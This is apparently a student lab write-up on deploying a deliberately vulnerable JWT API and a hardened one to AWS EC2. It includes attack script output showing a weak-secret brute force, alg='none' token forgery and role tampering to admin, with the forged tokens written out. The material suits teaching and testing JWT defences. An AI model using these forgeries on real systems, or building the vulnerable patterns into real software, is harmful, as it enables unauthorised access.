# Cloud Deployment — AWS EC2

Deployment of the vulnerable/secure JWT API pair (`app_vulnerable.py`,
`app_secure.py`) to a single AWS EC2 instance, and re-verification of
the attacks and defenses from `ATTACK_RESULTS.md` / `DEFENSE_RESULTS.md`
against that instance over the public internet.

## Infrastructure

| Item | Value |
|---|---|
| Region | `ap-southeast-3` (Jakarta) |
| AMI ID | `ami-0df5942677c41f8a0` (newest AL2023 x86_64 at provisioning time) |
| Instance ID | `i-040d756e80c77abdb` |
| Instance type | `t3.micro` |
| Key pair name | `kel7-jwt-key` |
| Security group ID | `sg-0e5c3ead97480a864` (`kel7-jwt-sg`), in the default VPC `vpc-0117fa92912115203` |
| Public IP (this deployment) | `15.232.134.67` |

Security group ingress rules (verified with `aws ec2 describe-security-groups`):

| Protocol | Port | Source |
|---|---|---|
| TCP | 22 | `117.20.61.0/24` |
| TCP | 5050 | `117.20.61.0/24` |
| TCP | 5051 | `117.20.61.0/24` |

The allowed source is the `/24` block covering the team's public IP
(`117.20.61.87`) rather than a bare `/32`, so the rule still restricts
access to that ISP block only, not to the whole internet.

## AWS CLI commands used

```bash
# Key pair
aws ec2 create-key-pair \
  --key-name kel7-jwt-key \
  --region ap-southeast-3 \
  --query 'KeyMaterial' --output text > kel7-jwt-key.pem
chmod 400 kel7-jwt-key.pem

# Security group (default VPC)
aws ec2 create-security-group \
  --group-name kel7-jwt-sg \
  --description "Kelompok 7 JWT lab: SSH + app ports from team IP" \
  --vpc-id vpc-0117fa92912115203 \
  --region ap-southeast-3
# -> returns sg-0e5c3ead97480a864

# Ingress rules: SSH, vulnerable API, secure API, from the team IP block only
aws ec2 authorize-security-group-ingress \
  --group-id sg-0e5c3ead97480a864 \
  --protocol tcp --port 22 --cidr 117.20.61.0/24 \
  --region ap-southeast-3

aws ec2 authorize-security-group-ingress \
  --group-id sg-0e5c3ead97480a864 \
  --protocol tcp --port 5050 --cidr 117.20.61.0/24 \
  --region ap-southeast-3

aws ec2 authorize-security-group-ingress \
  --group-id sg-0e5c3ead97480a864 \
  --protocol tcp --port 5051 --cidr 117.20.61.0/24 \
  --region ap-southeast-3

# Launch the instance
aws ec2 run-instances \
  --image-id ami-0df5942677c41f8a0 \
  --instance-type t3.micro \
  --key-name kel7-jwt-key \
  --security-group-ids sg-0e5c3ead97480a864 \
  --region ap-southeast-3 \
  --count 1
# -> returns i-040d756e80c77abdb

# Fetch the public IP once running
aws ec2 describe-instances \
  --instance-ids i-040d756e80c77abdb \
  --region ap-southeast-3 \
  --query 'Reservations[0].Instances[0].PublicIpAddress' --output text
```

## Steps performed on the instance

1. SSH in with the key pair:
   ```bash
   ssh -i kel7-jwt-key.pem ec2-user@15.232.134.67
   ```
2. Install Python and git, clone the repo, create a virtualenv, install
   dependencies:
   ```bash
   sudo dnf install -y python3 git
   git clone <repo-url> jwt-lab
   cd jwt-lab
   python3 -m venv venv
   ./venv/bin/pip install -r requirements.txt
   ```
3. Generate a random `JWT_SECRET` for `app_secure.py` (the value itself
   is not recorded in this file or in git; only the generation method
   is):
   ```bash
   python3 -c "import secrets; print(secrets.token_hex(32))"
   ```
   The printed hex string was exported as `JWT_SECRET` in the shell
   that started `app_secure.py`. `app_secure.py` exits at startup if
   `JWT_SECRET` is unset (unless `ALLOW_DEV_SECRET=1` is set), so this
   step is required before it will run.
4. Start both apps in the background on the instance:
   ```bash
   nohup ./venv/bin/python app_vulnerable.py > vuln.log 2>&1 &
   JWT_SECRET=<generated-secret> nohup ./venv/bin/python app_secure.py > secure.log 2>&1 &
   ```
   `app_vulnerable.py` listens on port 5050, `app_secure.py` on 5051.

## Verification: attacks and defenses run against the cloud instance

All three attack scripts were pointed at the EC2 instance with
`TARGET_URL`, from the local machine, and `defense_checks.py` was run
locally (it starts and stops its own `app_secure.py` processes
internally with a random `JWT_SECRET` on ports 5061/5062; it has no
`TARGET_URL` option, so it was not pointed at the remote host). The
transcripts below are the real output of these runs, captured on
2026-11-29 (WIB).

### Attack 1, 2, 3 against the vulnerable API (port 5050)

```bash
TARGET_URL=http://15.232.134.67:5050 ./venv/bin/python attack_1_bruteforce_secret.py
TARGET_URL=http://15.232.134.67:5050 ./venv/bin/python attack_2_alg_none_forgery.py
TARGET_URL=http://15.232.134.67:5050 ./venv/bin/python attack_3_privilege_escalation.py
```

```
=== Attack 1: Brute-force the JWT secret ===

[*] Step 1: logging in as regular user 'alice' to get a real token
    POST /login -> status 200
    body: {"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIifQ.d2OSEhQTXoXudSiLP-pHMf1xTfig0HD4lfdgZMtkc5c"}

[*] Captured token:
    eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIifQ.d2OSEhQTXoXudSiLP-pHMf1xTfig0HD4lfdgZMtkc5c

[*] Step 2: trying common secrets against the token signature
    tried '123456' -> failed (bad signature)
    tried 'password' -> failed (bad signature)
    tried 'admin' -> failed (bad signature)
    tried 'letmein' -> failed (bad signature)
    tried 'qwerty' -> failed (bad signature)
    tried 'secret' -> SUCCESS, signature verified

[+] SUCCESS: real JWT secret found = 'secret'
[+] Decoded payload with recovered secret: {'username': 'alice', 'role': 'user'}
```

```
=== Attack 2: Forge token with alg 'none' ===

[*] Crafting unsigned token with payload: {'sub': 'alice', 'username': 'alice', 'role': 'user'}
[*] Forged alg=none token:
    eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhbGljZSIsInVzZXJuYW1lIjoiYWxpY2UiLCJyb2xlIjoidXNlciJ9.

[*] Sending forged token to GET /profile
    GET /profile -> status 200
    body: {"role":"user","username":"alice"}

[+] SUCCESS: server accepted the unsigned alg='none' token.
```

```
=== Attack 3: Privilege escalation via role tampering ===

[*] Step 1: logging in as regular user 'alice'
    POST /login -> status 200
    body: {"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFsaWNlIiwicm9sZSI6InVzZXIifQ.d2OSEhQTXoXudSiLP-pHMf1xTfig0HD4lfdgZMtkc5c"}

[*] Step 2: confirming the real user token CANNOT access /admin
    GET /admin (as alice/user) -> status 403
    body: {"error":"forbidden: admin role required"}

[*] Step 3: forging a token with role tampered to 'admin'
    forged payload: {'sub': 'alice', 'username': 'alice', 'role': 'admin'}
    forged token: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhbGljZSIsInVzZXJuYW1lIjoiYWxpY2UiLCJyb2xlIjoiYWRtaW4ifQ.

[*] Step 4: accessing GET /admin with the forged token
    GET /admin (forged role=admin) -> status 200
    body: {"message":"welcome to the admin panel","username":"alice"}

[+] SUCCESS: privilege escalation to admin succeeded.
```

**Verdict:** all 3 attacks succeed against the cloud-hosted vulnerable
API, matching `ATTACK_RESULTS.md`.

### Attack 1, 2, 3 against the secure API (port 5051)

```bash
TARGET_URL=http://15.232.134.67:5051 ./venv/bin/python attack_1_bruteforce_secret.py
TARGET_URL=http://15.232.134.67:5051 ./venv/bin/python attack_2_alg_none_forgery.py
TARGET_URL=http://15.232.134.67:5051 ./venv/bin/python attack_3_privilege_escalation.py
```

```
=== Attack 1: Brute-force the JWT secret ===

[*] Step 1: logging in as regular user 'alice' to get a real token
    POST /login -> status 200
    body: {"access_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGljZSIsInR5cGUiOiJhY2Nlc3MiLCJqdGkiOiIzZDI4ZDE2ZTkwNmQ0M2E5YmU2OTA2ZTk5ZTIwNzE1YSIsImlhdCI6MTc5NTk1NjI5OCwiZXhwIjoxNzk1OTU2NTk4fQ.yN1IUKMbH85l18jbeVgsB5IhVrkOQbguVseihuKRX_4","expires_in":300,"refresh_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGljZSIsInR5cGUiOiJyZWZyZXNoIiwianRpIjoiNmQ0YTRjOWZlN2Y3NGM1OThlYzBjMTliNzViM2Q4OTEiLCJpYXQiOjE3OTU5NTYyOTgsImV4cCI6MTc5NTk1OTg5OH0.OCBQ0N17yIueNCpSPAyIURTYzQeqYC18X5GdBwowwvM","token_type":"Bearer"}

[*] Captured token:
    eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGljZSIsInR5cGUiOiJhY2Nlc3MiLCJqdGkiOiIzZDI4ZDE2ZTkwNmQ0M2E5YmU2OTA2ZTk5ZTIwNzE1YSIsImlhdCI6MTc5NTk1NjI5OCwiZXhwIjoxNzk1OTU2NTk4fQ.yN1IUKMbH85l18jbeVgsB5IhVrkOQbguVseihuKRX_4

[*] Step 2: trying common secrets against the token signature
    tried '123456' -> failed (bad signature)
    tried 'password' -> failed (bad signature)
    tried 'admin' -> failed (bad signature)
    tried 'letmein' -> failed (bad signature)
    tried 'qwerty' -> failed (bad signature)
    tried 'secret' -> failed (bad signature)
    tried 'changeme' -> failed (bad signature)
    tried 'jwtsecret' -> failed (bad signature)
    tried 'supersecret' -> failed (bad signature)
    tried 'test' -> failed (bad signature)

[-] FAILED: secret not found in wordlist.
```

```
=== Attack 2: Forge token with alg 'none' ===

[*] Crafting unsigned token with payload: {'sub': 'alice', 'username': 'alice', 'role': 'user'}
[*] Forged alg=none token:
    eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhbGljZSIsInVzZXJuYW1lIjoiYWxpY2UiLCJyb2xlIjoidXNlciJ9.

[*] Sending forged token to GET /profile
    GET /profile -> status 401
    body: {"error":"invalid or expired token"}

[-] FAILED: server rejected the forged token.
```

```
=== Attack 3: Privilege escalation via role tampering ===

[*] Step 1: logging in as regular user 'alice'
    POST /login -> status 200
    body: {"access_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGljZSIsInR5cGUiOiJhY2Nlc3MiLCJqdGkiOiIxYTg4YzA0NDg2MWQ0YjllYmE3NzY5NGIzOGI4ZGY1MyIsImlhdCI6MTc5NTk1NjI5OCwiZXhwIjoxNzk1OTU2NTk4fQ.EnXF_ltka3OJUEmbrjiDEWQwLc_mtxpdChgdxhaePgU","expires_in":300,"refresh_token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJhbGljZSIsInR5cGUiOiJyZWZyZXNoIiwianRpIjoiMmRjZjliNjVlNWFjNGRjNGIxMzhiY2JkMmNiMmMwYjgiLCJpYXQiOjE3OTU5NTYyOTgsImV4cCI6MTc5NTk1OTg5OH0.PzCM0jrUSLAiDdn41ENrYwxnZqoU3Kjy02hbAt3aZ3Q","token_type":"Bearer"}

[*] Step 2: confirming the real user token CANNOT access /admin
    GET /admin (as alice/user) -> status 403
    body: {"error":"forbidden: admin role required"}

[*] Step 3: forging a token with role tampered to 'admin'
    forged payload: {'sub': 'alice', 'username': 'alice', 'role': 'admin'}
    forged token: eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhbGljZSIsInVzZXJuYW1lIjoiYWxpY2UiLCJyb2xlIjoiYWRtaW4ifQ.

[*] Step 4: accessing GET /admin with the forged token
    GET /admin (forged role=admin) -> status 401
    body: {"error":"invalid or expired token"}

[-] FAILED: server rejected the forged admin token.
```

**Verdict:** all 3 attacks fail against the cloud-hosted secure API,
matching `DEFENSE_RESULTS.md`.

### defense_checks.py (Extra 1-6)

```bash
./venv/bin/python defense_checks.py
```

```
--- Extra 1: role tampering with a token re-signed using guessed secret 'secret' (HS256) ---
    GET /admin (HS256 signed with 'secret', role=admin) -> status 401  body: {"error":"invalid or expired token"}
--- Extra 2: token without exp (signed with guessed secret) ---
    GET /admin (no exp) -> status 401  body: {"error":"invalid or expired token"}
--- Extra 3: expiry (server started with ACCESS_TTL=2) ---
    GET /profile immediately -> status 200  body: {"role":"user","username":"alice"}
    GET /profile after 3s -> status 401  body: {"error":"invalid or expired token"}
--- Extra 4: refresh token rotation ---
    POST /refresh -> status 200
    GET /profile with new access token -> status 200  body: {"role":"user","username":"alice"}
    POST /refresh again with OLD refresh token (reuse) -> status 401  body: {"error":"invalid or expired refresh token"}
    GET /profile using refresh token as access token -> status 401  body: {"error":"invalid or expired token"}
--- Extra 5: logout / revocation ---
    GET /profile before logout -> status 200  body: {"role":"user","username":"alice"}
    POST /logout -> status 200  body: {"message":"logged out"}
    GET /profile after logout (same token) -> status 401  body: {"error":"invalid or expired token"}
    POST /refresh after logout -> status 401  body: {"error":"invalid or expired refresh token"}
--- Extra 6: login rate limiting (12 wrong-password attempts, limit 10/60s per IP) ---
    attempt  1: status 401 {"error":"invalid credentials"}  Retry-After=None
    attempt  2: status 401 {"error":"invalid credentials"}  Retry-After=None
    attempt  3: status 401 {"error":"invalid credentials"}  Retry-After=None
    attempt  4: status 401 {"error":"invalid credentials"}  Retry-After=None
    attempt  5: status 401 {"error":"invalid credentials"}  Retry-After=None
    attempt  6: status 401 {"error":"invalid credentials"}  Retry-After=None
    attempt  7: status 401 {"error":"invalid credentials"}  Retry-After=None
    attempt  8: status 401 {"error":"invalid credentials"}  Retry-After=None
    attempt  9: status 429 {"error":"too many login attempts, try again later"}  Retry-After=60
    attempt 10: status 429 {"error":"too many login attempts, try again later"}  Retry-After=60
    attempt 11: status 429 {"error":"too many login attempts, try again later"}  Retry-After=60
    attempt 12: status 429 {"error":"too many login attempts, try again later"}  Retry-After=60
```

**Verdict:** all six extra defenses hold, matching `DEFENSE_RESULTS.md`.
This script runs its own local `app_secure.py` processes (ports
5061/5062) and has no option to target a remote host, so it was run
locally rather than against the EC2 instance; attacks 1-3 above already
confirm the deployed secure API behaves the same way over the network.

## Instance lifecycle

At the end of this deployment/verification task the EC2 instance was
**stopped**, not terminated, so it can be restarted later for a demo
without redoing the setup in this document:

```bash
aws ec2 stop-instances --instance-ids i-040d756e80c77abdb --region ap-southeast-3
aws ec2 wait instance-stopped --instance-ids i-040d756e80c77abdb --region ap-southeast-3
```

To start it again for a demo:

```bash
aws ec2 start-instances --instance-ids i-040d756e80c77abdb --region ap-southeast-3
```

Note that the public IP may change on restart unless an Elastic IP is
allocated; re-check it with `aws ec2 describe-instances` after
starting.

**Reminder:** a stopped instance still incurs ongoing EBS storage
charges even though compute billing stops. The instance must be fully
**terminated** after the final demo/assignment submission:

```bash
aws ec2 terminate-instances --instance-ids i-040d756e80c77abdb --region ap-southeast-3
```
